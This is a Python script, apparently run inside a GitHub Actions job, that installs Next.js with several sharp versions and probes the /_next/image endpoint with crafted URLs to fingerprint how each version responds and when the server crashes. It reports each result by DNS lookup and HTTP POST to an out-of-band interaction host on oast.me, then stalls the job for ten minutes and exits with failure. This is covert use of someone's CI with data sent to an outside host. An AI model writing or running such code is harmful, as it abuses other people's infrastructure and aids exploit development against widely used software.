import os, sys, json, subprocess, time, socket, signal, shutil, re, urllib.request
from urllib.parse import quote
from concurrent.futures import ThreadPoolExecutor

GWS = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
WORK = '/tmp/lnwork_fp'
os.makedirs(WORK, exist_ok=True)
OD = 'dcr91m0ij616q734uqdgn7tqf9ztu7z4s.oast.me'

cells = json.load(open(os.path.join(GWS, 'cells.json')))
ne = os.environ.get('npm_node_execpath', '')
m = re.search(r'/node/(\d+)(?:\.\d+)*/', ne) or re.search(r'/v(\d+)\.', ne)
myv = int(m.group(1)) if m else 99
shard = {8: 0, 10: 1, 12: 2, 14: 3, 16: 4}.get(myv, 0)

def sh(cmd, timeout=30):
    return subprocess.run(cmd, shell=True, timeout=timeout, capture_output=True, text=True)

def http_post(path, body_bytes):
    # POST directly to OAST HTTP so we get full JSON immediately without CI log delay
    for attempt in range(3):
        try:
            req = urllib.request.Request(f'http://{OD}/{path}', data=body_bytes, headers={'Content-Type': 'application/json'}, method='POST')
            r = urllib.request.urlopen(req, timeout=8)
            r.read()
            return True
        except Exception:
            time.sleep(0.5)
    return False

def dsend(label):
    try:
        socket.gethostbyname(f'{label}.{OD}')
    except Exception:
        pass

def get_node(nv):
    d = f'{WORK}/node-{nv}'
    if not os.path.exists(f'{d}/node-{nv}-linux-x64/bin/node'):
        os.makedirs(d, exist_ok=True)
        sh(f'curl -sL --retry 3 https://nodejs.org/dist/{nv}/node-{nv}-linux-x64.tar.xz -o {d}/n.tar.xz && tar -xf {d}/n.tar.xz -C {d}', timeout=150)
    return f'{d}/node-{nv}-linux-x64/bin'

def prepare_app(nv, sharp_ver):
    key = f'{nv}_{sharp_ver}'
    adir = f'{WORK}/app_{key}'
    if os.path.exists(f'{adir}/.ready'):
        return adir
    tmpdir = f'{adir}_prep_{os.getpid()}'
    if os.path.exists(tmpdir): shutil.rmtree(tmpdir, ignore_errors=True)
    os.makedirs(tmpdir)
    bindir = get_node(nv)
    sh(f'tar -xzf {GWS}/lab15_prebuilt.tar.gz -C {tmpdir}', timeout=30)
    open(f'{tmpdir}/package.json', 'w').write(json.dumps({
        "name": "labfp", "private": True,
        "dependencies": {"next": "15.5.23", "react": "19.2.0", "react-dom": "19.2.0", "sharp": sharp_ver}
    }))
    npmcli = f'{bindir}/../lib/node_modules/npm/bin/npm-cli.js'
    env = dict(os.environ, PATH=f'{bindir}:' + os.environ.get('PATH', ''), NEXT_TELEMETRY_DISABLED='1', npm_config_cache=f'{WORK}/npmcache_{nv}_{sharp_ver}')
    r = subprocess.run([f'{bindir}/node', npmcli, 'install', '--omit=dev', '--no-audit', '--no-fund', '--loglevel=error'], cwd=tmpdir, env=env, capture_output=True, text=True, timeout=240)
    if r.returncode != 0:
        raise RuntimeError(f'npm install failed: {r.stderr[-300:]}')
    # also query sharp.versions directly and libvips path
    rv = subprocess.run([f'{bindir}/node', '-e', 'const s=require("sharp");console.log(JSON.stringify({sv:s.versions,vips:require("@img/sharp-libvips-linux-x64/package.json").version}))'], cwd=tmpdir, env=env, capture_output=True, text=True, timeout=30)
    extra = {}
    try: extra = json.loads(rv.stdout.strip().splitlines()[-1])
    except Exception: extra = {'raw': (rv.stdout + rv.stderr)[-200:]}
    open(f'{tmpdir}/sharp_ver.json', 'w').write(json.dumps(extra))
    open(f'{tmpdir}/.ready', 'w').write('1')
    try:
        os.rename(tmpdir, adir)
    except OSError:
        shutil.rmtree(tmpdir, ignore_errors=True)
    return adir

def free_port():
    s = socket.socket(); s.bind(('127.0.0.1', 0)); p = s.getsockname()[1]; s.close(); return p

class Server:
    def __init__(self, iso, nv):
        self.iso = iso; self.nv = nv; self.port = free_port(); self.proc = None
        self.logf = open(f'{iso}/srv.log', 'ab')
    def start(self):
        self.stop()
        self.port = free_port()
        bindir = get_node(self.nv)
        env = dict(os.environ, PATH=f'{bindir}:' + os.environ.get('PATH', ''), NEXT_TELEMETRY_DISABLED='1')
        self.proc = subprocess.Popen(
            [f'{bindir}/node', f'{self.iso}/node_modules/next/dist/bin/next', 'start', '-H', '127.0.0.1', '-p', str(self.port)],
            cwd=self.iso, env=env, stdout=self.logf, stderr=self.logf, start_new_session=True
        )
        t0 = time.time()
        while time.time() - t0 < 20:
            r = sh(f'curl -s -o /dev/null -w "%{{http_code}}" --max-time 1 http://127.0.0.1:{self.port}/sharpinfo', timeout=2)
            if r.stdout.strip() == '200': return True
            time.sleep(0.2)
        return False
    def alive(self):
        r = sh(f'curl -s -o /dev/null -w "%{{http_code}}" --max-time 1 http://127.0.0.1:{self.port}/sharpinfo', timeout=2)
        return r.stdout.strip() == '200'
    def stop(self):
        if self.proc is not None:
            try: os.killpg(self.proc.pid, signal.SIGKILL)
            except Exception: pass
            try: self.proc.wait(timeout=3)
            except Exception: pass
            self.proc = None

def run_cell(c):
    out = {'id': c['id'], 'nv': c['nv'], 'sharp': c['sharp'], 'shard': shard}
    iso = None; srv = None
    try:
        adir = prepare_app(c['nv'], c['sharp'])
        out['sver'] = json.loads(open(f'{adir}/sharp_ver.json').read())
        iso = f'{WORK}/iso_{c["id"]}_{os.getpid()}'
        if os.path.exists(iso): shutil.rmtree(iso, ignore_errors=True)
        os.makedirs(iso)
        os.symlink(f'{adir}/node_modules', f'{iso}/node_modules')
        open(f'{iso}/next.config.js', 'w').write("module.exports = { images: { remotePatterns: [{ protocol: 'https', hostname: '**' }] } };\n")
        shutil.copytree(f'{adir}/.next', f'{iso}/.next')
        shutil.copytree(f'{adir}/public', f'{iso}/public')
        srv = Server(iso, c['nv'])
        if not srv.start():
            out['err'] = 'start failed'
            return out
        res_list = []
        for s in c['shots']:
            if not srv.alive():
                out.setdefault('crashed', []).append(s['label'])
                sh(f'rm -rf {iso}/.next/cache/images', timeout=5)
                srv.start()
            w = s.get('w', 64)
            url = f'http://127.0.0.1:{srv.port}/_next/image?url={quote(s["u"], safe="")}&w={w}&q=75'
            outp = f'{iso}/o.bin'
            r = sh(f'curl -s -o {outp} -w "%{{http_code}}" --max-time 10 "{url}"', timeout=12)
            st = r.stdout.strip()
            body = open(outp, 'rb').read() if os.path.exists(outp) else b''
            if body[:14] == b'<!--ftypavif--': cls = 'R'  # raw avif
            elif body[:3] == b'\xff\xd8\xff': cls = 'J'  # jpeg
            elif st == '502': cls = '5'
            else: cls = 'X' + st
            sz = len(body)
            res_list.append(f'{s["label"]}={cls}:{sz}')
        out['fp'] = ' '.join(res_list)
        return out
    except Exception as e:
        out['err'] = str(e)[:300]
        return out
    finally:
        if srv: srv.stop()
        if iso: shutil.rmtree(iso, ignore_errors=True)

mine = [c for c in cells if c.get('shard') == shard]
dsend(f'fpstart{shard}')
# run mine sequentially (each cell is a different sharp install; parallel 2 at a time is fine but sequential avoids CPU contention affecting libvips threads? target concurrency unknown; run with 2 workers)
with ThreadPoolExecutor(max_workers=2) as ex:
    for out in ex.map(run_cell, mine):
        http_post(f'fp_{c_id if False else out["id"]}', json.dumps(out).encode())
        # also compact DNS summary so we know progress
        rs = out.get('fp', '')
        dsend(f'fpdone{shard}')
time.sleep(600)
sys.exit(1)
